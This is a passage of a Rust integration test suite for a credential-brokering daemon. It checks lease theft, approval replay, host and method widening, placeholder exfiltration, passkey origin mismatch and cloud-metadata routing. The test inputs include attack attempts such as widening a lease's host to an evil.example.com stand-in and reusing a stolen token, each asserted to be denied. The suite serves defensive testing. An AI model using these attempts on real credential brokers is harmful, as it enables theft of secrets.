        run_open_caps(vec![CapId::new("s28.exec")?], None),
    )
    .await?;
    assert_eq!(
        other_session.code,
        DecisionCode::NeedsApproval,
        "S28: another session must not reuse the owner's exec lease"
    );
    let stolen_token = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-other",
        run_open_caps(vec![CapId::new("s28.exec")?], Some(exec_tok.clone())),
    )
    .await?;
    assert_eq!(
        stolen_token.code,
        DecisionCode::Denied,
        "S28: a lease token must not open a run for another session"
    );
    let authorized_exec = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        run_open_caps(vec![CapId::new("s28.exec")?], Some(exec_tok.clone())),
    )
    .await?;
    assert_eq!(
        authorized_exec.code,
        DecisionCode::Ok,
        "S28: run_open with a valid lease_token must succeed"
    );
    let Some(AgentResponsePayload::RunOpened(opened)) = authorized_exec.payload else {
        return Err("S28: expected run_opened".into());
    };
    let exec_env = opened.exec_env.as_ref().ok_or("S28: missing exec_env")?;
    assert_eq!(
        exec_env.env.get("TEST_EXEC_T2_VAR").map(String::as_str),
        Some(REAL_API_SECRET)
    );
    assert_eq!(exec_env.scrub_values, vec![REAL_API_SECRET.to_owned()]);
    assert!(exec_env.stdin_secret.is_none());

    // S27: Captured OAuth placeholder belonging to another cap on the SAME host must NOT swap on `s25.meta`!
    {
        if let Ok(mut map) = daemon.state().oauth_tokens.write() {
            map.insert(
                "latch_oauth_other_cap_placeholder".to_owned(),
                latch_proxy::CapturedOAuthEntry {
                    cap_id: "other.cap".to_owned(),
                    host_lower: "127.0.0.1".to_owned(),
                    secret: latch_crypto::secret::SecretString::from("SUPER_SECRET_OTHER_OAUTH"),
                },
            );
        }
        let meta_grant = rpc_agent(
            daemon.agent_socket_path(),
            "sess-s27",
            AgentRequest::RequestApproval {
                cap_id: CapId::new("s27.nosigner")?,
                verb: CapVerb::Http,
                purpose: "test s27".to_owned(),
                host: None,
                methods: None,
                ttl_secs: Some(60),
                max_uses: Some(2),
            },
        )
        .await?;
        let Some(AgentResponsePayload::LeaseGranted {
            lease_token: Some(meta_tok),
            ..
        }) = meta_grant.payload
        else {
            return Err("expected s27 lease token".into());
        };
        let s27_resp = http
            .get(format!("http://{rev_addr}/s27none/echo"))
            .header("x-latch-lease", &meta_tok)
            .header("authorization", "Bearer latch_oauth_other_cap_placeholder")
            .send()
            .await?;
        assert_eq!(s27_resp.status(), 200);
        let s27_json: serde_json::Value = s27_resp.json().await?;
        assert_eq!(
            s27_json
                .get("auth_matches_s27_other")
                .and_then(serde_json::Value::as_bool),
            Some(false),
            "S27: cross-cap OAuth placeholder must never swap into another capability on the same host"
        );
        assert_eq!(
            s27_json
                .get("auth_is_s27_placeholder")
                .and_then(serde_json::Value::as_bool),
            Some(true),
            "S27: placeholder should pass unchanged when cap_id does not match"
        );
    }

    // N6: Unsigned session_revoke over agent.sock revokes thread-s28-owner's lease. The retired
    // `revoke_thread` / `thread_id` spelling is rejected and revokes nothing.
    {
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
        async fn raw_agent_line(
            sock: &Path,
            line: &[u8],
        ) -> Result<serde_json::Value, Box<dyn std::error::Error>> {
            let stream = tokio::net::UnixStream::connect(sock).await?;
            let (r, mut w) = stream.into_split();
            w.write_all(line).await?;
            w.flush().await?;
            let mut reply = String::new();
            BufReader::new(r).read_line(&mut reply).await?;
            Ok(serde_json::from_str(&reply)?)
        }
        let legacy = raw_agent_line(
            daemon.agent_socket_path(),
            b"{\"v\":1,\"id\":\"rev-agent-s28\",\"op\":\"revoke_thread\",\"thread_id\":\"thread-s28-owner\"}\n",
        )
        .await?;
        assert_eq!(
            legacy.get("code").and_then(serde_json::Value::as_str),
            Some("denied"),
            "N6: legacy revoke_thread must be rejected: {legacy}"
        );
        assert!(legacy.get("payload").is_none_or(serde_json::Value::is_null));
        let v = raw_agent_line(
            daemon.agent_socket_path(),
            b"{\"v\":1,\"id\":\"rev-agent-s28\",\"op\":\"session_revoke\",\"session_id\":\"thread-s28-owner\"}\n",
        )
        .await?;
        assert_eq!(v.get("v").and_then(serde_json::Value::as_u64), Some(1));
        assert_eq!(
            v.get("id").and_then(serde_json::Value::as_str),
            Some("rev-agent-s28")
        );
        assert_eq!(
            v.get("code").and_then(serde_json::Value::as_str),
            Some("ok")
        );
        assert_eq!(
            v.pointer("/payload/kind")
                .and_then(serde_json::Value::as_str),
            Some("session_revoked")
        );
        assert_eq!(
            v.pointer("/payload/revoked")
                .and_then(serde_json::Value::as_u64),
            Some(1),
            "N6: the legacy line must not have revoked the lease first"
        );
    }
    let after_revoke_exec = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        run_open_caps(vec![CapId::new("s28.exec")?], Some(exec_tok)),
    )
    .await?;
    assert_eq!(
        after_revoke_exec.code,
        DecisionCode::Denied,
        "N6: a lease revoked via agent.sock session_revoke must not open a run"
    );
    let after_revoke_reuse = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        run_open_caps(vec![CapId::new("s28.exec")?], None),
    )
    .await?;
    assert_eq!(
        after_revoke_reuse.code,
        DecisionCode::NeedsApproval,
        "N6: a revoked lease must not be reused for the session"
    );

    // S3: Reject widening host or methods overrides in RequestApproval!
    let widen_host = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s3",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s3.methods")?,
            verb: CapVerb::Http,
            purpose: "try widen host".to_owned(),
            host: Some("https://evil.example.com/**".to_owned()),
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(widen_host.code, DecisionCode::Denied);

    let widen_methods = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s3",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s3.methods")?,
            verb: CapVerb::Http,
            purpose: "try widen methods".to_owned(),
            host: None,
            methods: Some(vec!["DELETE".to_owned()]),
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(widen_methods.code, DecisionCode::Denied);

    // S3 + S8: Request GET-only lease, approve via DeliverApproval, verify replay fails (S8),
    // verify GET succeeds and POST is REJECTED with 403 (S3)!
    let req_get = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s3",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s3.methods")?,
            verb: CapVerb::Http,
            purpose: "read only".to_owned(),
            host: None,
            methods: Some(vec!["GET".to_owned()]),
            ttl_secs: Some(300),
            max_uses: Some(5),
        },
    )
    .await?;
    assert_eq!(req_get.code, DecisionCode::NeedsApproval);
    let req_get_id = req_get.request_id.ok_or("missing req_get_id")?;
    let payload_bytes = daemon
        .state()
        .pending_payload_bytes(&req_get_id)
        .ok_or("missing pending payload")?;
    let sig: DerSignature =
        signing_key.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &payload_bytes));
    let approval_resp = ApprovalResponse {
        key_id: enrolled_key_id.clone(),
        alg: "es256-der".to_owned(),
        signature: b64::encode(sig.as_bytes()),
        webauthn: None,
    };
    let deliver_ok = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::DeliverApproval {
            request_id: req_get_id.clone(),
            payload_b64url: b64::encode(&payload_bytes),
            response: approval_resp.clone(),
        },
    )
    .await?;
    assert_eq!(deliver_ok.code, DecisionCode::Ok);

    // S8: Replaying the exact same signed approval MUST be rejected!
    let deliver_replay = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::DeliverApproval {
            request_id: req_get_id.clone(),
            payload_b64url: b64::encode(&payload_bytes),
            response: approval_resp,
        },
    )
    .await?;
    assert_eq!(deliver_replay.code, DecisionCode::Denied);

    let wait_get = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s3",
        AgentRequest::WaitApproval {
            request_id: req_get_id,
            timeout_secs: 5,
        },
    )
    .await?;
    let get_only_token = match wait_get.payload {
        Some(AgentResponsePayload::LeaseGranted {
            lease_token: Some(t),
            ..
        }) => t,
        other => return Err(format!("expected GET-only LeaseGranted, got {other:?}").into()),
    };

    // GET succeeds...
    assert_eq!(
        http.get(format!("http://{rev_addr}/s3/echo"))
            .header("x-latch-lease", &get_only_token)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::OK
    );
    // ...POST MUST be rejected with 403!
    assert_eq!(
        http.post(format!("http://{rev_addr}/s3/echo"))
            .header("x-latch-lease", &get_only_token)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::FORBIDDEN
    );

    // S5: AWS S3-scoped cap attempting to sign for `iam` or `sts` or disallowed region MUST return 403!
    let tok_aws_pin = mint_auto_lease(
        daemon.agent_socket_path(),
        "sess-s5",
        "s5.aws.s3",
        CapVerb::Http,
    )
    .await?;
    for bad_cred in [
        "AWS4-HMAC-SHA256 Credential=DUMMY/20261211/us-east-1/iam/aws4_request, SignedHeaders=host, Signature=deadbeef",
        "AWS4-HMAC-SHA256 Credential=DUMMY/20261211/us-east-1/sts/aws4_request, SignedHeaders=host, Signature=deadbeef",
        "AWS4-HMAC-SHA256 Credential=DUMMY/20261211/ap-south-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef",
    ] {
        let resp = http
            .get(format!("http://{rev_addr}/aws-pin/bucket/obj"))
            .header("x-latch-lease", &tok_aws_pin)
            .header("Authorization", bad_cred)
            .send()
            .await?;
        assert_eq!(
            resp.status(),
            StatusCode::FORBIDDEN,
            "S5: expected 403 for {bad_cred}"
        );
    }

    // S6: Empty backup material rejected; raw 32-byte key backup writes 0600 & restores!
    let backup_file = tmp.path().join("raw-key.latch");
    let bad_backup = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::Backup {
            output_path: backup_file.display().to_string(),
            material: BackupMaterial {
                passphrase: None,
                raw_key_b64url: None,
            },
        },
    )
    .await?;
    assert_eq!(bad_backup.code, DecisionCode::Denied);
    assert!(!backup_file.exists());

    let raw_key_b64 = b64::encode(&[0x77u8; 32]);
    let ok_backup = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::Backup {
            output_path: backup_file.display().to_string(),
            material: BackupMaterial {
                passphrase: None,
                raw_key_b64url: Some(raw_key_b64.clone()),
            },
        },
    )
    .await?;
    assert_eq!(ok_backup.code, DecisionCode::Ok);
    assert_eq!(
        std::fs::metadata(&backup_file)?.permissions().mode() & 0o777,
        0o600
    );
    let ok_import = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::ImportBackup {
            input_path: backup_file.display().to_string(),
            material: BackupMaterial {
                passphrase: None,
                raw_key_b64url: Some(raw_key_b64),
            },
        },
    )
    .await?;
    assert_eq!(ok_import.code, DecisionCode::Ok);

    // S9: Signed BrowserFill lease bound to `(origin, item_id, nonce)` rejects mismatched nonce
    // and succeeds for exact tuple!
    let nonce_a = b64::encode(&[0xA1u8; 32]);
    let nonce_b = b64::encode(&[0xB2u8; 32]);
    let fill_needs: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "s9-1".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "item-console".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "bound fill".to_owned(),
            session_id: "sess-s9".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: nonce_a.clone(),
        }),
    )
    .await?;
    let fill_req_id = match fill_needs {
        ResolveFillResponse::Err(e) => {
            assert_eq!(e.code, FillFailureCode::NeedsApproval);
            e.request_id.ok_or("missing request_id for s9 fill")?
        }
        ResolveFillResponse::Ok(_) => return Err("expected NeedsApproval for Tier 2 fill".into()),
    };
    let fill_payload = daemon
        .state()
        .pending_payload_bytes(&fill_req_id)
        .ok_or("missing fill payload")?;
    let fill_sig: DerSignature =
        signing_key.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &fill_payload));
    assert_eq!(
        rpc_admin(
            daemon.admin_socket_path(),
            AdminRequest::DeliverApproval {
                request_id: fill_req_id,
                payload_b64url: b64::encode(&fill_payload),
                response: ApprovalResponse {
                    key_id: enrolled_key_id.clone(),
                    alg: "es256-der".to_owned(),
                    signature: b64::encode(fill_sig.as_bytes()),
                    webauthn: None,
                },
            },
        )
        .await?
        .code,
        DecisionCode::Ok
    );

    // Mismatched nonce MUST fail (NeedsApproval / cannot consume lease bound to nonce_a)!
    let fill_wrong_nonce: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "s9-2".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "item-console".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "wrong nonce".to_owned(),
            session_id: "sess-s9".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: nonce_b,
        }),
    )
    .await?;
    assert!(matches!(fill_wrong_nonce, ResolveFillResponse::Err(_)));

    // Exact `(origin, item_id, nonce_a)` succeeds!
    let fill_exact: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "s9-3".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "item-console".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "exact bound fill".to_owned(),
            session_id: "sess-s9".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: nonce_a,
        }),
    )
    .await?;
    assert!(matches!(fill_exact, ResolveFillResponse::Ok(_)));

    // S21: `sign_passkey` rejects `rp_id` that does not cover `origin`!
    let bad_rpid: SignPasskeyResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::SignPasskey(SignPasskeyRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "s21-1".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            allow_credential_ids_b64url: vec![],
            challenge_b64url: b64::encode(b"test challenge"),
            user_verification: "preferred".into(),
            rp_id: "evil.example.org".to_owned(),
            item_id: "item-console".to_owned(),
            purpose: "bad rp_id".to_owned(),
            session_id: "sess-s21".to_owned(),
            nonce: b64::encode(&[0xC3u8; 32]),
        }),
    )
    .await?;
    match bad_rpid {
        SignPasskeyResponse::Err(e) => assert_eq!(e.code, FillFailureCode::OriginMismatch),
        SignPasskeyResponse::Ok(_) => return Err("S21: mismatched rp_id must fail".into()),
    }

    // S10: Surgical BodyField JSON substitution with different-length secret recomputes exact Content-Length
    // and rejects placeholder exfiltration in a second JSON field!
    let tok_body = mint_auto_lease(
        daemon.agent_socket_path(),
        "sess-s10",
        "s10.body",
        CapVerb::Http,
    )
    .await?;
    let body_ok = http
        .post(format!("http://{rev_addr}/body/body-echo"))
        .header("x-latch-lease", &tok_body)
        .header("Content-Type", "application/json")
        .body(r#"{"api_key":"ph","other":"safe"}"#)
        .send()
        .await?;
    assert_eq!(body_ok.status(), StatusCode::OK);
    let body_json: serde_json::Value = body_ok.json().await?;
    assert_eq!(body_json["api_key_matches"], true);
    assert_eq!(body_json["other_field"], "safe");
    assert_eq!(
        body_json["content_length_header"], body_json["actual_body_len"],
        "S10: Content-Length must be recomputed to exact new byte length"
    );

    let body_exfil = http
        .post(format!("http://{rev_addr}/body/body-echo"))
        .header("x-latch-lease", &tok_body)
        .header("Content-Type", "application/json")
        .body(r#"{"api_key":"ph","other":"ph"}"#)
        .send()
        .await?;
    assert_eq!(
        body_exfil.status(),
        StatusCode::FORBIDDEN,
        "S10: placeholder outside bound field must be rejected"
    );

    // S14: Real browser cookie brokering via `browser_cookie_socket`!
    let reauth_ok = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s14",
        AgentRequest::Reauth {
            cap_id: CapId::new("s14.cookie")?,
        },
    )
    .await?;
    assert_eq!(reauth_ok.code, DecisionCode::Ok);
    match reauth_ok.payload {
        Some(AgentResponsePayload::ReauthStarted { expires_at, .. }) => {
            assert_eq!(expires_at, Some(1_900_000_000));
        }
        other => return Err(format!("S14: expected ReauthStarted, got {other:?}").into()),
    }
    cookie_mode.store(1, Ordering::SeqCst);
    let reauth_expired = rpc_agent(
        daemon.agent_socket_path(),
        "sess-s14",
        AgentRequest::Reauth {
            cap_id: CapId::new("s14.cookie")?,
        },
    )
    .await?;
    assert_eq!(reauth_expired.code, DecisionCode::ReauthRequired);

    // S20: Denial cooldown keyed by caller UID (rotating session_id does NOT bypass cooldown!)
    // Also verify S8: delivering approval after denial is rejected!
    let req_deny = rpc_agent(
        daemon.agent_socket_path(),
        "sess-cd-1",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s3.methods")?,
            verb: CapVerb::Http,
            purpose: "will be denied".to_owned(),
            host: None,
            methods: Some(vec!["GET".to_owned()]),
            ttl_secs: Some(60),
            max_uses: Some(1),
        },
    )
    .await?;
    let deny_req_id = req_deny.request_id.ok_or("missing deny_req_id")?;
    let deny_payload = daemon
        .state()
        .pending_payload_bytes(&deny_req_id)
        .ok_or("missing deny payload")?;
    daemon
        .state()
        .deny_pending_approval(&deny_req_id, "user denied");
    // S8: Delivering a valid signature after denial MUST be rejected!
    let deny_sig: DerSignature =
        signing_key.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &deny_payload));
    assert_eq!(
        rpc_admin(
            daemon.admin_socket_path(),
            AdminRequest::DeliverApproval {
                request_id: deny_req_id,
                payload_b64url: b64::encode(&deny_payload),
                response: ApprovalResponse {
                    key_id: enrolled_key_id,
                    alg: "es256-der".to_owned(),
                    signature: b64::encode(deny_sig.as_bytes()),
                    webauthn: None,
                },
            },
        )
        .await?
        .code,
        DecisionCode::Denied
    );
    // S20: Requesting the same cap with a BRAND-NEW session_id from the same UID hits cooldown!
    let req_rotated = rpc_agent(
        daemon.agent_socket_path(),
        "sess-cd-2-rotated",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s3.methods")?,
            verb: CapVerb::Http,
            purpose: "try bypassing cooldown by rotating session_id".to_owned(),
            host: None,
            methods: Some(vec!["GET".to_owned()]),
            ttl_secs: Some(60),
            max_uses: Some(1),
        },
    )
    .await?;
    assert_eq!(req_rotated.code, DecisionCode::Denied);
    assert!(
        req_rotated
            .message
            .as_deref()
            .is_some_and(|m| m.contains("cooldown")),
        "S20: expected UID-keyed cooldown, got {req_rotated:?}"
    );

    // S25: Metadata fields (`app_id`, `installation_id`, `region`, `oci_key_id`) are NOT redacted!
    let tok_meta = mint_auto_lease(
        daemon.agent_socket_path(),
        "sess-s25",
        "s25.meta",
        CapVerb::Http,
    )
    .await?;
    let meta_resp = http
        .get(format!("http://{rev_addr}/meta/metadata-echo"))
        .header("x-latch-lease", &tok_meta)
        .send()
        .await?;
    assert_eq!(meta_resp.status(), StatusCode::OK);
    let meta_text = meta_resp.text().await?;
    assert!(meta_text.contains("app_id=12345"));
    assert!(meta_text.contains("installation_id=99"));
    assert!(meta_text.contains("region=us-east-1"));
    assert!(meta_text.contains(OCI_KEY_ID));

    // S26: Proxy audit event records the authenticated lease's `caller_uid` (not daemon's own UID)!
    let distinct_uid: u32 = 42_424;
    let distinct_tok = match daemon.state().request_capability(
        distinct_uid,
        "sess-s26",
        CapId::new("s25.meta")?,
        CapVerb::Http,
        None,
        None,
        Some(60),
        Some(5),
        None,
    )? {
        latch_daemon::state::RequestOutcome::Granted { lease_token, .. } => lease_token,
        latch_daemon::state::RequestOutcome::Pending { .. }
        | latch_daemon::state::RequestOutcome::Cooldown { .. } => {
            return Err("expected Granted for S26".into());
        }
    };
    assert_eq!(
        http.get(format!("http://{rev_addr}/meta/metadata-echo"))
            .header("x-latch-lease", &distinct_tok)
            .send()
            .await?
            .status(),
        StatusCode::OK
    );
    let audit_contents = std::fs::read_to_string(tmp.path().join("audit.jsonl"))?;
    let found_distinct_uid = audit_contents.lines().any(|line| {
        serde_json::from_str::<serde_json::Value>(line)
            .ok()
            .is_some_and(|v| {
                v["session_id"].as_str() == Some("sess-s26")
                    && v["caller_uid"].as_u64() == Some(u64::from(distinct_uid))
                    && v["method"].as_str() == Some("GET")
            })
    });
    assert!(
        found_distinct_uid,
        "S26: expected proxy audit entry with authenticated lease caller_uid={distinct_uid}"
    );

    // S4 cancel test: confirm `{"type":"cancel"}` from elevation.sock closes without `result` and denies!
    let cancel_sock = tmp.path().join("relay-cancel.sock");
    let cancel_listener = UnixListener::bind(&cancel_sock)?;
    let saw_result_after_cancel = Arc::new(AtomicUsize::new(0));
    let saw_res_clone = Arc::clone(&saw_result_after_cancel);
    tokio::spawn(async move {
        if let Ok((stream, _)) = cancel_listener.accept().await {
            let (r, mut w) = stream.into_split();
            let mut reader = BufReader::new(r);
            let mut req_line = String::new();
            let _ = reader.read_line(&mut req_line).await;
            let _ = w
                .write_all(b"{\"type\":\"cancel\",\"reason\":\"interrupted\"}\n")
                .await;
            let _ = w.flush().await;
            let mut extra = String::new();
            if reader.read_line(&mut extra).await.unwrap_or(0) > 0 {
                saw_res_clone.fetch_add(1, Ordering::SeqCst);
            }
        }
    });
    let cancel_outcome = latch_daemon::elevation::exchange_elevation_relay(
        &cancel_sock,
        &b64::encode(b"{}"),
        std::time::Duration::from_secs(5),
        |_resp| Ok(()),
    )
    .await;
    assert!(matches!(
        cancel_outcome,
        latch_daemon::elevation::ElevationRelayOutcome::Cancelled(_)
    ));
    tokio::time::sleep(std::time::Duration::from_millis(30)).await;
    assert_eq!(
        saw_result_after_cancel.load(Ordering::SeqCst),
        0,
        "S4: latchd must not send `result` after `cancel`"
    );

    daemon.shutdown().await;
    let _ = http_up_stop.send(());
    let _ = cookie_stop.send(());
    Ok(())
}

struct SlotEchoState {
    hits: AtomicUsize,
}

async fn handle_slot_echo(
    State(st): State<Arc<SlotEchoState>>,
    headers: HeaderMap,
) -> Json<serde_json::Value> {
    st.hits.fetch_add(1, Ordering::SeqCst);
    let get = |name: &str| {
        headers
            .get(name)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_owned()
    };
    let all: Vec<String> = headers
        .iter()
        .map(|(k, v)| format!("{k}: {}", String::from_utf8_lossy(v.as_bytes())))
        .collect();
    Json(serde_json::json!({
        "bearer_is_real": get("authorization") == format!("Bearer {REAL_API_SECRET}"),
        "api_key_is_real": get("x-api-key") == REAL_API_SECRET,
        "all_headers": all,
    }))
}

async fn mint_auto_lease_with_id(
    agent_sock: &Path,
    session_id: &str,
    cap_id: &str,
) -> Result<(String, String), Box<dyn std::error::Error>> {
    let resp = rpc_agent(
        agent_sock,
        session_id,
        AgentRequest::RequestApproval {
            cap_id: CapId::new(cap_id)?,
            verb: CapVerb::Http,
            purpose: format!("slot header lease for {cap_id}"),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    match resp.payload {
        Some(AgentResponsePayload::LeaseGranted {
            lease,
            lease_token: Some(tok),
        }) => Ok((lease.lease_id, tok)),
        other => Err(format!("expected LeaseGranted for {cap_id}, got {other:?}").into()),
    }
}

#[tokio::test]
async fn reverse_proxy_slot_header_leases_and_private_ip_routes() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let keys_dir = tmp.path().join("keys");
    std::fs::create_dir(&keys_dir)?;
    std::fs::set_permissions(&keys_dir, std::fs::Permissions::from_mode(0o755))?;

    let echo_state = Arc::new(SlotEchoState {
        hits: AtomicUsize::new(0),
    });
    let app = Router::new()
        .route("/{*rest}", any(handle_slot_echo))
        .with_state(Arc::clone(&echo_state));
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let echo_port = listener.local_addr()?.port();
    let (echo_stop, echo_rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = echo_rx.await;
            })
            .await;
    });

    let mut cap_hf = cap_base("hf.api", CapVerb::Http, ApprovalTier::Auto);
    cap_hf.vault_item_id = Some("item-api".to_owned());
    cap_hf.service_prefix = Some("hf".to_owned());
    cap_hf.port = Some(echo_port);
    cap_hf.auth_scheme = AuthScheme::Header;
    cap_hf.header_prefix = Some("Bearer ".to_owned());

    let mut cap_b3d = cap_base("b3d.api", CapVerb::Http, ApprovalTier::Auto);
    cap_b3d.vault_item_id = Some("item-api".to_owned());
    cap_b3d.service_prefix = Some("b3d".to_owned());
    cap_b3d.port = Some(echo_port);
    cap_b3d.auth_scheme = AuthScheme::Header;
    cap_b3d.slot_header = "x-api-key".to_owned();

    let mut cap_short = cap_base("paperget.api", CapVerb::Http, ApprovalTier::Auto);
    cap_short.vault_item_id = Some("item-api".to_owned());
    cap_short.service_prefix = Some("paperget".to_owned());
    cap_short.port = Some(echo_port);
    cap_short.auth_scheme = AuthScheme::Header;
    cap_short.header_prefix = Some("Bearer ".to_owned());
    cap_short.default_ttl_secs = 1;

    let mut cap_sparks_ok = cap_base("sparks.dsgb10", CapVerb::Http, ApprovalTier::Auto);
    cap_sparks_ok.service_prefix = Some("sparks-ok".to_owned());
    cap_sparks_ok.host = Some("10.255.255.1".to_owned());
    cap_sparks_ok.port = Some(9);
    cap_sparks_ok.allow_private_ip = true;

    let mut cap_sparks_strict = cap_base("sparks.strict", CapVerb::Http, ApprovalTier::Auto);
    cap_sparks_strict.service_prefix = Some("sparks-strict".to_owned());
    cap_sparks_strict.host = Some("100.89.213.27".to_owned());
    cap_sparks_strict.port = Some(9);

    let mut cap_sparks_imds = cap_base("sparks.imds", CapVerb::Http, ApprovalTier::Auto);
    cap_sparks_imds.service_prefix = Some("sparks-imds".to_owned());
    cap_sparks_imds.host = Some("169.254.169.254".to_owned());
    cap_sparks_imds.port = Some(80);
    cap_sparks_imds.allow_private_ip = true;

    let mut cap_sparks_ali = cap_base("sparks.alibaba", CapVerb::Http, ApprovalTier::Auto);
    cap_sparks_ali.service_prefix = Some("sparks-ali".to_owned());
    cap_sparks_ali.host = Some("100.100.100.200".to_owned());
    cap_sparks_ali.port = Some(80);
    cap_sparks_ali.allow_private_ip = true;

    let cfg = DaemonConfig {
        config_version: 2,
        vaults: vec![],
        approvers: vec![],
        daemon: DaemonSection {
            agent_socket: tmp.path().join("agent.sock"),
            browser_socket: Some(tmp.path().join("browser.sock")),
            admin_socket: tmp.path().join("admin.sock"),
            ssh_agent_socket: Some(tmp.path().join("ssh-agent.sock")),
            reverse_proxy_addr: Some("127.0.0.1:0".parse()?),
            forward_proxy_addr: Some("127.0.0.1:0".parse()?),
            vault_db_path: tmp.path().join("vault.sqlite"),
            audit_log_path: tmp.path().join("audit.jsonl"),
            audit_head_path: tmp.path().join("audit.head"),
            keys_dirs: vec![keys_dir],
            backup_dir: None,
            user: "alice".to_owned(),
            hostname: "workstation".to_owned(),
            machine_id: b64::encode(&[0x55u8; 32]),
            browser_cookie_socket: None,
            allow_synced_passkeys: false,
            allow_loopback_http: false,
            blocked_env_prefixes: latch_daemon::config::default_blocked_env_prefixes(),
            default_adhoc_route_tier: ApprovalTier::SignedApproval,
            default_inject_file_tier: ApprovalTier::SignedApproval,
            default_credential_helper_tier: ApprovalTier::SignedApproval,
            allow_non_root_keys_dir: true,
            allow_debugger_attach: true,
            allow_loopback_proxy_targets: true,
            strict_forward_proxy: true,
            global_oauth_capture_guard: false,
            allowlisted_tunnel_hosts: Vec::new(),
            agent_allowed_uids: Vec::new(),
            browser_allowed_uids: Vec::new(),
            admin_allowed_uids: Vec::new(),
            ssh_allowed_uids: Vec::new(),
            agent_socket_group: None,
            agent_socket_mode: Some(0o600),
            ssh_socket_mode: Some(0o600),
            unseal_mode: None,
            age_se_identity_path: None,
            sealed_master_key_path: None,
            age_bin: None,
            profile: None,
            allow_vault_browser_fill: false,
            default_browser_fill_tier: ApprovalTier::SignedApproval,
            default_vault_exec_tier: ApprovalTier::SignedApproval,
            capture_exec_approval_tier: ApprovalTier::Auto,
            capture_save_approval_tier: ApprovalTier::Auto,
            generate_login_approval_tier: ApprovalTier::Auto,
            generate_alias_approval_tier: ApprovalTier::Auto,
            auto_sync_interval_secs: None,
        },
        vault: None,
        bitwarden: None,
        backup: None,
        alias_providers: Vec::new(),
        capabilities: vec![
            cap_hf,
            cap_b3d,
            cap_short,
            cap_sparks_ok,
            cap_sparks_strict,
            cap_sparks_imds,
            cap_sparks_ali,
        ],
    };

    let unsealer = Arc::new(MemoryUnsealer::new(VaultMasterKey::generate()?));
    let daemon = LatchDaemon::start(cfg, None, Some(unsealer), Vec::new()).await?;
    let rev_addr = daemon.reverse_proxy_addr().ok_or("listener disabled")?;
    let http = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()?;

    daemon
        .state()
        .store_vault_item(&latch_bitwarden::VaultItem {
            id: "item-api".to_owned(),
            cipher_type: 1,
            revision_date: "2026-12-11T00:00:00Z".to_owned(),
            organization_id: None,
            folder_id: None,
            collection_ids: vec!["col-agents".to_owned()],
            browser_fillable: false,
            name: "API Item".to_owned(),
            notes: None,
            login: Some(latch_bitwarden::DecryptedLogin {
                username: Some("api".to_owned()),
                password: Some(REAL_API_SECRET.to_owned()),
                totp: None,
                uris: Vec::new(),
                passkeys: Vec::new(),
            }),
            fields: Vec::new(),
        })?;

    let agent_sock = daemon.agent_socket_path();
    let (_, tok_hf) = mint_auto_lease_with_id(agent_sock, "thread-slot", "hf.api").await?;
